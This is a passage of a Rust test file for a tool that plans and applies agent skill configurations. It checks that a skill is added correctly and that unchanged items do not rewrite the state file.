    let skills: Vec<(String, Action)> = plan
        .skills
        .iter()
        .map(|c| (c.name.clone(), c.action))
        .collect();
    assert_eq!(skills, [("t".to_string(), Action::Add)]);
    assert_eq!(world.apply(&plan), 0);

    assert_eq!(skill_body(&claude, "s"), "repo skill");
    let saved = world.saved().agent("claude");
    assert!(saved.skills.contains_key("s"));
    assert!(saved.skills.contains_key("t"));
}

#[test]
fn unchanged_items_do_not_rewrite_the_state_file() {
    let mut world = World::new();
    let claude = world.agent("claude", &[]);

    let plan = world.plan("claude", &claude, world.desired("x", "s", "p"), false);
    assert_eq!(world.apply(&plan), 0);
    assert_ne!(world.saved().agent("claude"), Default::default());

    std::fs::remove_file(world.dirs.state_file()).unwrap();
    let plan = world.plan("claude", &claude, world.desired("x", "s", "p"), false);
    assert!(actions(&plan).iter().all(|(_, _, a)| *a == Action::Keep));
    assert_eq!(world.apply(&plan), 0);
    assert!(!world.dirs.state_file().exists());
}
